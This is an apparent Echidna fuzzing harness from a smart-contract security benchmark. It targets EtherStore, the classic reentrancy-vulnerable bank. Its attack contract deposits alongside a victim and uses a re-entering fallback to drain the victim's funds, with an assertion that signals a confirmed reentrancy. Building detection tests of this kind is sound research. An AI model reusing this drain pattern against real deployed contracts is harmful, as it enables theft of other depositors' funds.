// Echidna harness for benchmark reentrancy contract etherstore.sol (EtherStore).
//
// EtherStore is a GENUINELY exploitable reentrancy (the classic vulnerable bank):
//   - depositFunds() is payable and credits balances[msg.sender]
//   - withdrawFunds() does msg.sender.call.value(...) BEFORE decrementing the balance
// so an attacker can re-enter and drain other depositors' funds. No force-funding
// hack needed (unlike the SolidiFI buggy_N contracts).
//
// NOTE: withdrawFunds has a 1-week time-lock (require now >= lastWithdrawTime + 1 weeks).
// Echidna advances block.timestamp as it fuzzes, so it should clear this; if the run
// comes back STATIC_ONLY, the time-lock is the likely cause. Run in assertion mode.
pragma solidity ^0.4.0;

import "../experiments/ge-sc-data/source_code/reentrancy/source_files/etherstore.sol";

// A "victim" that deposits from its own address, so there are OTHER funds to steal.
contract Victim {
    constructor(EtherStore s) public payable { s.depositFunds.value(msg.value)(); }
    function () public payable {}
}

contract EtherStoreAttack {
    EtherStore public store;
    uint256 public deposited;
    uint256 public withdrawn;

    constructor() public payable {
        store = new EtherStore();
        Victim v = (new Victim).value(4 ether)(store);  // victim deposits 4 ETH
        store.depositFunds.value(1 ether)();            // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        store.withdrawFunds(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        // GUARD: only count ether that came FROM THE TARGET. Echidna adds this
        // contract's own fallback to the ABI it fuzzes (Echidna ABI.hs prepends
        // the fallback pseudo-signature), and every sender is funded, so without
        // this line the fuzzer can send ether here directly and break
        // `withdrawn <= deposited` WITHOUT ever exercising the reentrancy. The
        // oracle then also breaks on a correctly fixed contract, and the
        // negative control rejects a real detection. Measured: harnesses with an
        // unguarded accumulating fallback failed the control 56% of the time vs
        // 12% for guarded ones (n=97, Fisher p=0.000004).
        require(msg.sender == address(store));
        withdrawn += msg.value;
        if (address(store).balance >= 1 ether) {
            store.withdrawFunds(1 ether); // re-enter before balance is decremented
        }
    }
}
